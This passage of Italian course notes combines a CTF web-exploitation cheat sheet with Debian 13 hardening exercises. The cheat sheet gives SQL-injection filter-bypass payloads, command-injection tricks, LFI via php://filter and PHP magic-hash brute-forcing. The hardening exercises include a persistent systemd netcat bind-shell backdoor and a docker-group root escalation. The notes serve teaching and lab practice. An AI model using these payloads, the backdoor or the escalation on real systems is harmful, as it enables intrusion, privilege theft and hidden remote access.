**Quando:** `$x == substr(md5($x),0,N)` o `md5($pw)=="0e..."` (confronto
loose PHP).

``` python
import hashlib, itertools, re
for i in itertools.count():
    x="0e"+str(i); h=hashlib.md5(x.encode()).hexdigest()[:24]
    if re.match(r"0e\d{22}$", h): print(x); break   # input 0e... il cui hash è 0e+cifre
```

### A7. SQLi UNION con blacklist (no-time) — annidamento

**Quando:** `preg_replace('/UNION|SELECT|FROM|FLAG/i','',$x)` applicato
UNA volta. 1. Annida le keyword: `UNUNIONION`→`UNION`,
`SELSELECTECT`→`SELECT`, `FRFROMOM`→`FROM`, `flflagag`→`flag` (anche nei
NOMI di tabella/colonna che il filtro mutila). 2. Dump schema, poi i
dati:

    email = x' UNUNIONION SELSELECTECT group_concat(table_name) FRFROMOM information_schema.tables-- -
    email = x' UNUNIONION SELSELECTECT <colonna> FRFROMOM <tabella>-- -

### A8. Command injection con filtri (TIMP) — bypass

**Quando:** input in una shell con blacklist (caratteri, parole, spazio)
e output troncato. - Spazio vietato → **TAB** `%09` o `${IFS}`. - Parola
vietata (es. “flag”) → **quote-removal** `fl'a'g` (la shell toglie gli
apici). - Output troncato a N char → **finestre** `cut -cN-M` e
ricomponi. - Trova il file: `find%09/%09-iname%09fl'a'g.txt`.

### A9. Download lento / a catena (FlagDownloader)

**Quando:** “download gratuito lento”; il file arriva a pezzi via JS. 1.
Guarda il JS: trova l’endpoint dei blocchi (`/download/flag/<token>`).
2. Segui la catena a piena velocità (ogni blocco dà il token del
prossimo):

``` python
import urllib.request, json
tok="0"; out=""
while True:
    d=json.loads(urllib.request.urlopen("http://host/download/flag/"+tok).read())
    if "err" in d: break
    out+=d["c"]; tok=d.get("n")
    if not tok or out.rstrip().endswith("}"): break
print(out)
```

### A10. .git esposto — recupero manuale (iForgot)

**Quando:** `curl $U/.git/HEAD` risponde `ref: ...` ma `git clone`
fallisce (no dumb-http). 1. `curl $U/.git/logs/HEAD` → hash dei commit.
2. Scarica gli oggetti (zlib) e cammina i tree:

``` python
import urllib.request, zlib
def o(h): return zlib.decompress(urllib.request.urlopen(B+"objects/"+h[:2]+"/"+h[2:]).read())
# commit -> 'tree <hash>' ; tree -> entries 'mode name\0 20byteSHA' ; blob -> file (anche cancellati)
```

(È esattamente ciò che fa `attack_git`: usalo come riferimento.)

### A11. Flussi dietro login (Curious George, Sn4ck, Shells’ Revenge 2)

**Quando:** la vuln è dietro registrazione/login. Il browser in-app non
apre `http://`: usa il **tuo Chrome** o `curl` con cookie jar. 1.
Registrati, poi logga tenendo i cookie: `curl -c jar -b jar ...` (segui
i 302/303). 2. **Analizza la sessione**: se è un cookie firmato → A3; se
c’è `is_admin`/`role` nel cookie base64/JSON → manomettilo; se è PHP →
cerca IDOR/privesc post-login. 3. Trovata l’area autenticata, cerca la
feature vulnerabile (upload→A? , cmdi→A8, SSRF→A4).

### A12. IDOR su API / token prevedibile (EasyNotes, Password changer)

- **IDOR API:** se il JS fa `fetch('/api/x/'+id)`, scorri gli id
  (`for i in $(seq 0 50)`): la risorsa di `userid:0` è l’admin.
- **Token = base64 di un dato noto:** se un redirect ha `?token=Ym9i`
  (=`bob`), rigenera per admin `echo -n admin | base64` e vai diretto,
  saltando i blocchi delle pagine precedenti.

### A13. Stego / contenuto visuale (NFT gallery)

**Quando:** la flag sembra dentro un’immagine.

``` bash
strings img.jpg | grep -i flag        # testo appeso
exiftool img.jpg                       # metadati/commenti
binwalk -e img.jpg                     # file nascosti dentro
steghide extract -sf img.jpg           # (se JPEG, con/ senza password)
zsteg img.png                          # (PNG) LSB
```

Prova anche id/parametri nascosti dell’endpoint che serve le immagini.

### A14. LFI con wrapper/filtri variabili (Light or Dark?)

**Quando:** un parametro è un nome file con un filtro (“deve contenere
.css”). 1. Leggi i sorgenti:
`?f=php://filter/convert.base64-encode/resource=index.php` →
`base64 -d`. 2. Rispetta il filtro: accoda l’estensione o mettila nel
`resource=`. 3. Se `php://`/`data://` sono spenti e il null byte è
morto: prova `..` traversal a varie profondità verso `/flag`,
`/etc/passwd`. Se ogni wrapper è chiuso e non c’è un file flag leggibile
→ non estraibile headless (documentalo).

### A15. Firma/random prevedibile (TrulyRandomSignature)

**Quando:** una firma/token usa un PRNG debole o seme prevedibile
(`srand(time())`, LCG, `Math.random`). 1. Recupera lo stato: cattura più
output consecutivi; se è `mt_rand` seminato col tempo, il seme è
~`time()` → riproduci la sequenza con lo stesso seme. 2. Rigenera la
firma attesa offline e inviala. (Se la chiave è forte/HMAC vero → vedi
A3.)


# Parte II — Hardening di sistema (Debian 13)

## CySec P1 — Hardening (prova pratica, Debian 13)

Soluzione passo-passo di **tutti** gli esercizi di hardening del prof.
Ambiente: VM **Debian 13 (trixie)**. Regola d’oro: i file sudoers si
modificano SEMPRE con `sudo visudo -f /etc/sudoers.d/NOME` (valida la
sintassi prima di salvare; un sudoers rotto ti blocca sudo).

Legenda verifica: `#` = da root, `$` = da utente non privilegiato.

> **Scenario d’esame:** gli esercizi girano dentro **container/VM
> headless** (niente GUI); tu lavori dal **desktop Debian 13**. Primo
> gesto consigliato: **aprire SSH** e lavorare da lì, e **fare uno
> snapshot** prima di toccare il sistema. Tutta la §0 copre questo.

------------------------------------------------------------------------

### 0. Setup: SSH subito + snapshot + modifiche reversibili

#### 0.1 Entrare via SSH nella VM/container headless

Dal desktop. Prima trova l’IP della macchina target (dalla sua console:
`ip -4 a` o `hostname -I`; dal desktop sulla stessa rete:
`nmap -sn 192.168.0.0/24`).

``` bash
# sulla target, se sshd non c'e':
sudo apt install -y openssh-server && sudo systemctl enable --now ssh

# dal desktop: chiave (meglio della password) e copia
ssh-keygen -t ed25519 -f ~/.ssh/esame            # una volta
ssh-copy-id -i ~/.ssh/esame.pub utente@IP_TARGET  # chiede la password 1 volta
ssh -i ~/.ssh/esame utente@IP_TARGET              # dentro
```

Alias comodo in `~/.ssh/config` (poi basta `ssh esame`):

    Host esame
        HostName IP_TARGET
        User utente
        IdentityFile ~/.ssh/esame

**Lavora dentro una sessione persistente** così una disconnessione non
uccide il lavoro:

``` bash
tmux            # o: screen ;  riattacco dopo un drop: tmux attach
```

**Trasferire file** (consegne, script, dump):

``` bash
scp -i ~/.ssh/esame solve.sh utente@IP_TARGET:~/     # desktop -> target
scp -i ~/.ssh/esame utente@IP_TARGET:~/flag.txt .    # target -> desktop
```

**Raggiungere un servizio interno** (es. web della challenge su :80
della target) dal browser del desktop:

``` bash
ssh -i ~/.ssh/esame -L 8080:localhost:80 utente@IP_TARGET   # poi apri http://localhost:8080
```

#### 0.2 Snapshot PRIMA di modificare (per tornare indietro)

Lo snapshot si fa di solito **dall’hypervisor/host** (non da dentro la
VM). Usa quello che hai:

``` bash
# VirtualBox
VBoxManage snapshot "NomeVM" take "pre-esercizio"
VBoxManage snapshot "NomeVM" restore "pre-esercizio"
VBoxManage snapshot "NomeVM" list

# KVM/libvirt (virsh)
virsh snapshot-create-as NomeVM pre-esercizio "stato pulito"
virsh snapshot-list NomeVM
virsh snapshot-revert NomeVM pre-esercizio

# LXD/LXC
lxc snapshot NomeContainer pre
lxc restore  NomeContainer pre

# Docker: non ha snapshot veri, ma puoi fissare lo stato in un'immagine
docker commit NomeContainer backup:pre     # ripristino: docker run ... backup:pre
```

#### 0.3 Se NON hai accesso all’hypervisor: reversibilità da dentro

Quando puoi solo stare dentro la macchina, rendi reversibili le
modifiche (soprattutto a `/etc`, dove un errore ti blocca fuori).
**etckeeper** versiona `/etc` con git:

``` bash
sudo apt install -y etckeeper          # da ora ogni modifica a /etc e' tracciata (git)
sudo etckeeper commit "stato iniziale"  # snapshot manuale
# dopo aver sbagliato:
sudo git -C /etc log --oneline
sudo git -C /etc checkout -- etc/sudoers   # ripristina un file
```

In alternativa, backup mirato prima di ogni file critico:

``` bash
sudo cp /etc/sudoers /etc/sudoers.bak            # e verifica sempre con: sudo visudo -c
sudo tar czf /root/etc-pre.tgz /etc              # backup di tutto /etc
```

> Regola: **snapshot/commit prima**, modifica, **verifica subito** (un
> comando che deve riuscire + uno che deve fallire). Se ti chiudi fuori
> da sudo/SSH, lo snapshot è l’unica via rapida.

------------------------------------------------------------------------

### 1. sudo: un utente può eseguire solo un comando (es. nmap)

``` bash
sudo visudo -f /etc/sudoers.d/nmap
```

Contenuto:

    alice   ALL=(ALL) /usr/bin/nmap

**Verifica:** `$ sudo nmap -sn 127.0.0.1` funziona;
`$ sudo cat /etc/shadow` → “command not allowed”. `which nmap` per il
path esatto. NOPASSWD davanti al comando se non vuoi la password.

### 2. sudo: può eseguire nmap ma NON con un parametro (es. non `-p`)

sudo 1.9.10+ (c’è su trixie) interpreta un argomento che inizia con `^`
come **regex**.

    # /etc/sudoers.d/nmap
    alice   ALL=(ALL) /usr/bin/nmap, !/usr/bin/nmap ^.*-p.*$

La prima regola concede `nmap`; la seconda (negata con `!`) vieta
qualsiasi invocazione i cui argomenti contengano `-p`. **Verifica:**
`$ sudo nmap 127.0.0.1` ok; `$ sudo nmap -p 80 127.0.0.1` → negato.

Fallback senza regex (solo glob `*`):

    alice   ALL=(ALL) /usr/bin/nmap, !/usr/bin/nmap *-p*

> Limite: la blacklist copre solo le forme che scrivi. È più robusto
> l’approccio a whitelist (elenca solo le invocazioni permesse) quando
> possibile.

### 3. Trovare tutti gli eseguibili con SUID

``` bash
find / -type f -perm -4000 -print 2>/dev/null
# con dettagli:
find / -type f -perm -4000 -exec ls -l {} \; 2>/dev/null
```

`-4000` = bit SUID. (Un attaccante li cerca per privesc: cfr. GTFOBins.)

### 4. Trovare tutti gli eseguibili con SGID

``` bash
find / -type f -perm -2000 -print 2>/dev/null
```

SUID+SGID insieme: `find / -type f -perm -6000 2>/dev/null`.

### 5. Unit systemd: shell aperta sulla rete (netcat listen → /bin/bash) + connessione

> Backdoor didattica, SOLO sulla tua VM. Debian 13 usa `netcat-openbsd`
> (niente `-e`): uso una FIFO.

``` bash
sudo tee /etc/systemd/system/backdoor.service >/dev/null <<'EOF'
[Unit]
Description=netcat bind shell (lab)
After=network.target

[Service]
ExecStart=/bin/sh -c 'rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2>&1 | nc -l -p 4444 > /tmp/f'
Restart=always

[Install]
WantedBy=multi-user.target
EOF

sudo systemctl daemon-reload
sudo systemctl enable --now backdoor.service
```

**Connessione dalla tua macchina:**

``` bash
nc <IP_DELLA_VM> 4444
```

Se hai `netcat-traditional` la riga è più semplice:
`ExecStart=/bin/nc -l -p 4444 -e /bin/bash`. Smontaggio:
`sudo systemctl disable --now backdoor.service && sudo rm /etc/systemd/system/backdoor.service`.

### 6. PAM: policy password (min 8, maiuscole, minuscole, simboli)

``` bash
sudo apt install libpam-pwquality
```

Modifica `/etc/security/pwquality.conf` (o i parametri sulla riga PAM):

    minlen = 8
    ucredit = -1    # almeno 1 maiuscola
    lcredit = -1    # almeno 1 minuscola
    ocredit = -1    # almeno 1 simbolo
    dcredit = 0     # cifre non obbligatorie (metti -1 se le vuoi)

Verifica la riga in `/etc/pam.d/common-password`:

    password requisite pam_pwquality.so retry=3

**Verifica:** `$ passwd` e prova `abc` → rifiutata; `Password1!` →
accettata. \> `*credit = -N` = minimo N caratteri di quella classe
(positivo = bonus, non obbligo).

### 7. Password a GRUB (no boot con parametri kernel non standard)

``` bash
grub-mkpasswd-pbkdf2         # digiti la password, copi l'hash grub.pbkdf2.sha512...
```

Aggiungi in `/etc/grub.d/40_custom`:

    set superusers="root"
    password_pbkdf2 root grub.pbkdf2.sha512.10000.XXXX....

Per far **avviare normalmente** le voci ma chiedere la password solo per
**editarle** (tasto `e`) o per la console, rendi le voci
`--unrestricted`: in `/etc/grub.d/10_linux` metti
`CLASS="--class gnu-linux --class gnu --class os --unrestricted"`. Poi:

``` bash
sudo update-grub
```

**Verifica:** riavvia, premi `e` su una voce → GRUB chiede
utente/password.

### 8. /var/log leggibile solo da root

``` bash
sudo chown root:root /var/log
sudo chmod 700 /var/log
```

**Verifica:** `$ ls /var/log` → “Permission denied”; `# ls /var/log` ok.
\> Caveat: alcuni servizi scrivono i log come utente dedicato (non root)
e potrebbero rompersi. \> In pratica si usa spesso `750` con gruppo
`adm` (`chmod 750 /var/log; chown root:adm /var/log`), \> ma per
l’esercizio “solo root” la risposta è `700`.

### 9. Utente che può fare `cat` dei log ma NON è admin (sudoers)

``` bash
sudo visudo -f /etc/sudoers.d/logreader
```

    logger  ALL=(root) NOPASSWD: /usr/bin/cat /var/log/*

**Verifica:** `$ sudo cat /var/log/syslog` ok; `$ sudo -l` mostra solo
quel comando; `$ sudo bash` negato. \> Caveat importante: in sudoers `*`
matcha anche `/`, quindi `sudo cat /var/log/../etc/shadow` \>
passerebbe. Per chiuderlo davvero servirebbe uno script wrapper che
`realpath` il file e rifiuta \> fuori da `/var/log`. Per l’esercizio
basta la regola sopra, ma cita il limite.

### 10. Processi con un file descriptor aperto in /var/log (lsof)

``` bash
sudo lsof +D /var/log            # ricorsivo sulla cartella
# oppure, solo i file aperti ora:
sudo lsof /var/log/*
```

Colonne utili: `COMMAND PID USER FD NAME`. (Tipicamente `rsyslogd`,
`systemd-journald`.)

### 11. Docker per privilege escalation

Se l’utente è nel gruppo `docker` (`id` per verificarlo), monta il
filesystem host e diventi root:

``` bash
docker run --rm -it -v /:/host alpine chroot /host sh
# ora sei root sull'host: es. leggi la flag / aggiungi un sudoer
cat /host/root/flag.txt    # dentro il chroot: cat /root/flag.txt
```

Perché funziona: il demone Docker gira come root, quindi chi può
parlargli (gruppo `docker`) ha di fatto root. Variante senza chroot:
`-v /etc:/mnt` e modifichi `/mnt/shadow`/`sudoers`. \> Mitigazione: non
mettere utenti non fidati nel gruppo `docker`; usa `rootless` Docker.

### 12. File nella home scrivibile da tutti (world-writable)

``` bash
find /home -type f -perm -0002 -ls 2>/dev/null
```

`-perm -0002` = bit “others write” attivo. Fix: `chmod o-w <file>`.

### 13. Cartella nella home scrivibile da tutti

``` bash
find /home -type d -perm -0002 -ls 2>/dev/null
```

Se manca lo sticky bit su una dir world-writable è peggio: aggiungi
`-not -perm -1000` per trovare quelle senza sticky
(`find /home -type d -perm -0002 -not -perm -1000 2>/dev/null`).

### 14. Utente con password che scade ogni giorno

``` bash
sudo useradd -m giorno
sudo passwd giorno
sudo chage -M 1 giorno         # max 1 giorno di validità password
```

**Verifica:** `sudo chage -l giorno` → “Maximum number of days … : 1”.
\> `chage -M` = scadenza PASSWORD. Da non confondere con `usermod -e` /
`chage -E` = scadenza \> dell’ACCOUNT. Per forzare il cambio al prossimo
login: `chage -d 0 giorno`.

------------------------------------------------------------------------

### Iptables

Preambolo comune a tutti gli scenari “accetta solo X” (default-deny
fatto bene):

``` bash
sudo iptables -F
sudo iptables -P INPUT DROP
sudo iptables -P FORWARD DROP
sudo iptables -P OUTPUT ACCEPT
sudo iptables -A INPUT -i lo -j ACCEPT                                   # loopback
sudo iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
```

Rendi persistenti le regole: `sudo apt install iptables-persistent`
(salva al prompt) oppure `sudo iptables-save > /etc/iptables/rules.v4`.

### 15. Solo SSH (TCP 22)

``` bash
# (preambolo default-deny sopra) poi:
sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT
```

**Verifica:** `ssh` entra; un ping/altra porta dall’esterno cade.

### 16. SSH solo da 1.2.3.4 + webserver (80,443) da qualunque IP

``` bash
# (preambolo default-deny) poi:
sudo iptables -A INPUT -p tcp -s 1.2.3.4 --dport 22 -j ACCEPT
sudo iptables -A INPUT -p tcp -m multiport --dports 80,443 -j ACCEPT
```

SSH accettato SOLO con sorgente `1.2.3.4`; HTTP/HTTPS da ovunque.

### 17. Bloccare la navigazione Internet ma tenere il webserver funzionante

Gli utenti della macchina non devono poter navigare (niente connessioni
USCENTI nuove), ma il webserver locale deve rispondere a chi lo
contatta.

``` bash
sudo iptables -F
sudo iptables -P OUTPUT DROP                                              # blocca uscite nuove
sudo iptables -A OUTPUT -o lo -j ACCEPT
sudo iptables -A OUTPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT  # risposte del server
sudo iptables -A INPUT  -p tcp -m multiport --dports 80,443 -j ACCEPT     # richieste in ingresso
sudo iptables -A INPUT  -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT
```

Logica: il webserver riceve in INPUT (nuove) e risponde come ESTABLISHED
in OUTPUT → funziona. Un browser locale proverebbe una connessione
OUTPUT **nuova** → DROP → non naviga. \> Vuoi tenere SSH per
amministrare? aggiungi
`sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT`.

### 18. Solo SSH (22) + webserver (80,443)

``` bash
# (preambolo default-deny) poi:
sudo iptables -A INPUT -p tcp --dport 22 -j ACCEPT
sudo iptables -A INPUT -p tcp -m multiport --dports 80,443 -j ACCEPT
```

------------------------------------------------------------------------

#### Promemoria d’esame

- sudoers → sempre `visudo`, path assoluti (`which`), `sudo -l` per
  verificare.
- Permessi: `-4000` SUID, `-2000` SGID, `-0002` world-writable, `-1000`
  sticky.
- Firewall: pensa **default DROP + loopback + conntrack** e poi le
  eccezioni.
- `chage -M` password, `chage -E`/`usermod -e` account.
- Dopo ogni modifica: una verifica concreta (comando che deve riuscire +
  uno che deve fallire).
